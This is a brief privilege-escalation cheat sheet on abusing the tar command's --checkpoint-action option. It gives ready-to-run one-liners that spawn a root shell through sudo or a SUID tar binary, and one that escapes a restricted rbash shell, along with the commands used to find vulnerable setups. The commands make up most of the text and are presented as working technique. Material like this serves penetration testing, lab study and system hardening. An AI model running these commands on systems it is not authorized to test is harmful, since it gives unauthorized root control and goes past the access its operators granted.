# Privilege Escalation: tar

* **How it works:** The `tar` command is used to archive and compress files, but its `--checkpoint-action` option lets you execute custom system commands after every checkpoint.
* **When to use (Use Case):**
  * **Sudo Use Case:** When `sudo -l` shows `(ALL : ALL) NOPASSWD: /usr/bin/tar` (admin allowed `tar` to run as root, often for backup scripts).
  * **SUID Use Case:** When `linpeas.sh` or `find / -perm -4000 2>/dev/null` shows `tar` has the SUID bit (`-rwsr-xr-x`) owned by root.
  * **Shell Escape Use Case:** When you are trapped inside a restricted shell (`rbash`) and need to spawn a normal `/bin/sh` shell.

---

### 1. Sudo Method (Gain Root via `sudo`)
* **Use Case:** You have `sudo` permission on `tar` without a password.
```bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

### 2. SUID Method (Gain Root via SUID Bit)
* **Use Case:** The `tar` binary has SUID permission (`4755`) set by root. Note that `-p` inside `"/bin/sh -p"` is mandatory so the shell preserves root privileges.
```bash
./tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec="/bin/sh -p"
```

### 3. Restricted Shell Escape (`rbash` Bypass)
* **Use Case:** You are stuck in a limited shell where standard commands are blocked, and you want a clean `/bin/sh` shell as your current user.
```bash
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```
